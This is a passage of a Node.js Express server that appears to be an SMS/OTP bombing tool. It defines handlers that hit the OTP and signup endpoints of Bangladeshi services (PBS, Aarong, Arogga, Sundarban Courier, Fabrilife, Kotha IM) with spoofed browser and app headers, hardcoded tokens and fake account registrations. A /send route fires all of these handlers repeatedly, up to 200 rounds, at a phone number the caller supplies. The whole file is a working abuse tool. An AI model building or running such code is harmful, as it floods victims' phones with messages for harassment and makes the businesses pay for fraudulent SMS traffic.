  return safeRequest("api63_pbs", {
    method: "POST",
    url: "https://apialpha.pbs.com.bd/api/OTP/generateOTP",
    data: { userPhone: phone, otp: "" },
    headers: {
      accept: "*/*",
      "content-type": "application/json",
      origin: "https://pbs.com.bd",
      referer: "https://pbs.com.bd/",
      "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    },
  });
}

// Aarong (api64)
async function hitApi64(phone) {
  const url = "https://mcprod.aarong.com/graphql";
  const headers = {
    accept: "application/json",
    "accept-language": "en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6",
    "cache-control": "no-cache",
    "content-type": "application/json",
    origin: "https://www.aarong.com",
    pragma: "no-cache",
    priority: "u=1, i",
    referer: "https://www.aarong.com/",
    "sec-ch-ua": '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "sec-fetch-dest": "empty",
    "sec-fetch-mode": "cors",
    "sec-fetch-site": "same-site",
    store: "default",
    "user-agent":
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
  };

  const [checkCustomerExist, generateCustomerToken, resendOtp] = await Promise.all([
    safeRequest("api64_aarong_check_customer", {
      method: "POST",
      url,
      headers,
      data: {
        query: `query{ checkCustomerExist( mobile_number:"${phone}" email:"" ){ status message } }`,
      },
    }),
    safeRequest("api64_aarong_generate_token", {
      method: "POST",
      url,
      headers,
      data: {
        query:
          "mutation generateCustomerToken($email: String!, $password: String!, $type: String!, $mobile_number: String!) { generateCustomerToken( email: $email password: $password type: $type mobile_number: $mobile_number ) { token message } }",
        variables: {
          email: "",
          password: "",
          type: "mobile_number",
          mobile_number: phone,
        },
      },
    }),
    safeRequest("api64_aarong_resend_otp", {
      method: "POST",
      url,
      headers,
      data: {
        query:
          "mutation resendOtp($email: String, $mobile_number: String!, $type: String!) { resendOtp( input: { email: $email mobile_number: $mobile_number type: $type } ) }",
        variables: {
          email: "",
          mobile_number: phone,
          type: "mobile_number",
        },
      },
    }),
  ]);

  return {
    api: "api64_aarong",
    check_customer_exist: checkCustomerExist,
    generate_customer_token: generateCustomerToken,
    resend_otp: resendOtp,
  };
}

// Arogga (App)
async function hitApi65(phone) {
  const formData = new URLSearchParams({
    mobile: phone,
    fcmToken:
      "cQYjPWHHTDu1IVXnW90Xqs:APA91bHB71xe_ai41Vm-aq9DFkukrF9mAH13DPAIInmus7pykdI49PZTgqy4Qy5x8Q5TG6zd1HIOIGDCV8UH5K5l3rc1Z36R-km9T-NhotH3TBjhJOZ43Kw2xqr8lr3vuWgTMUHybMnR",
    referral: "",
  });
  return safeRequest("api65_arogga_app", {
    method: "POST",
    url: "https://api.arogga.com/auth/v1/sms/send?f=app&v=6.2.7&os=android&osv=33",
    data: formData,
    headers: {
      "User-Agent": "okhttp/4.9.2",
      "Content-Type": "application/x-www-form-urlencoded",
    },
  });
}

// Sundarban Courier (api66)
async function hitApi66(phone) {
  return safeRequest("api66_sundarban_courier", {
    method: "POST",
    url: "https://api-gateway.sundarbancourierltd.com/graphql",
    data: {
      operationName: "CreateAccessToken",
      variables: {
        accessTokenFilter: {
          userName: phone,
        },
      },
      query:
        "mutation CreateAccessToken($accessTokenFilter: AccessTokenInput!) { createAccessToken(accessTokenFilter: $accessTokenFilter) { message statusCode result { phone otpCounter __typename } __typename } }",
    },
    headers: {
      "Content-Type": "application/json",
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0)",
      "Accept-Language": "en-US,en;q=0.5",
      Referer: "https://customer.sundarbancourierltd.com/",
      Origin: "https://customer.sundarbancourierltd.com",
    },
  });
}

// Fabrilife
async function hitApi71(phone) {
  const [signupStep, otpStep] = await Promise.all([
    safeRequest("api71_fabrilife_signup", {
      method: "POST",
      url: "https://fabrilife.com/api/wp-json/wc/v2/user/register",
      data: { name: randomName(), email: `${phone}@gmail.com`, phone, password: "Riyaz@123" },
      headers: {
        "User-Agent": "okhttp/3.12.12",
        "Content-Type": "application/json",
      },
    }),
    safeRequest("api71_fabrilife_otp", {
      method: "POST",
      url: `https://fabrilife.com/api/wp-json/wc/v2/user/phone-login/${encodeURIComponent(phone)}`,
      headers: {
        "User-Agent": "okhttp/3.12.12",
        otpkey: "uzmgAMHfQrukDqV1ecZ2xJGwqjiVPnE0byuqw2MW",
      },
    }),
  ]);
  return { api: "api71_fabrilife", signup_step: signupStep, otp_step: otpStep };
}

// Kotha IM
async function hitApi72(phone) {
  const deviceId = crypto.randomUUID();
  const authStep = await safeRequest("api72_kotha_auth", {
    method: "POST",
    url: "https://user.kotha.im/mobile/api/deviceAuthWithRecipientStatus",
    data: { deviceId, recipient: `+88${phone}` },
    headers: {
      "User-Agent": "okhttp/4.12.0",
      "Content-Type": "application/json; charset=UTF-8",
    },
  });

  let token = null;
  try {
    token = JSON.parse(authStep.response || "{}").token || null;
  } catch (_) {}

  if (!token) {
    return {
      api: "api72_kotha",
      auth_step: authStep,
      otp_step: { status: "skipped", reason: "Token not found in response" },
    };
  }

  const otpStep = await safeRequest("api72_kotha_otp", {
    method: "POST",
    url: "https://user.kotha.im/mobile/api/sendOTPV2",
    data: { deviceId, recipient: `+88${phone}`, retryAttempt: 0 },
    headers: {
      "User-Agent":
        "kotha-android-version_0.1.20241002-code_285-os-sdk-level_33-manufacturer_OnePlus-model_GM1917-os-sdk-level_33",
      Authorization: token,
      "Content-Type": "application/json; charset=UTF-8",
    },
  });

  return { api: "api72_kotha", auth_step: authStep, otp_step: otpStep };
}

const handlers = [
  hitApi1, hitApi2, hitApi2_2, hitApi3, hitApi4, hitApi4_2, hitApi5, hitApi6,
  hitApi7, hitApi8, hitApi9, hitApi10, hitApi11, hitApi12, hitApi15, hitApi19,
  hitApi20, hitApi21, hitApi23, hitApi24, hitApi25, hitApi26, hitApi27, hitApi28,
  hitApi29, hitApi31, hitApi32, hitApi32_2, hitApi33, hitApi35, hitApi35_2,
  hitApi36, hitApi37, hitApi41, hitApi43, hitApi46, hitApi49, hitApi52, hitApi53,
  hitApi54, hitApi55, hitApi56, hitApi56_2, hitApi57, hitApi58, hitApi59,
  hitApi60, hitApi61, hitApi62, hitApi63, hitApi64, hitApi65, hitApi66,
  hitApi71, hitApi72,
];

function parseAmount(rawAmount) {
  const parsed = Number.parseInt(String(rawAmount ?? "1").trim(), 10);
  if (!Number.isFinite(parsed) || parsed < 1) return 1;
  return Math.min(parsed, 200); // Vercel serverless timeout এড়াতে প্রতি রিকোয়েস্টে সর্বোচ্চ ২০ রাউন্ড
}

app.get(["/", "/send"], async (req, res) => {
  const phone = String(req.query.phone || "").trim();
  if (!phone) {
    return res.status(400).json({
      status: "error",
      message:
        "Please provide a phone parameter. Example: /send?phone=01700000000&amount=2 developed by Efty",
    });
  }

  const amount = parseAmount(req.query.amount ?? req.query.ammount);
  const start = Date.now();

  const tasks = [];
  for (let round = 1; round <= amount; round++) {
    for (let idx = 0; idx < handlers.length; idx++) {
      const fn = handlers[idx];
      tasks.push({ round, idx, fn });
    }
  }

  const settled = await Promise.allSettled(
    tasks.map(async ({ round, fn }) => {
      const data = await fn(phone);
      return { round, ...data };
    })
  );

  const results = settled.map((item, i) => {
    const task = tasks[i];
    if (item.status === "fulfilled") {
      return item.value;
    }
    return {
      round: task.round,
      api: task.fn.name,
      status: "error",
      error: String(item.reason),
    };
  });

  return res.json({
    phone,
    amount,
    unique_handlers: handlers.length,
    total_executions: results.length,
    time_taken_seconds: Number(((Date.now() - start) / 1000).toFixed(3)),
    results,
  });
});

if (require.main === module) {
  const port = process.env.PORT || 3000;
  app.listen(port, () => console.log(`Server running on http://localhost:${port}`));
}

module.exports = app;
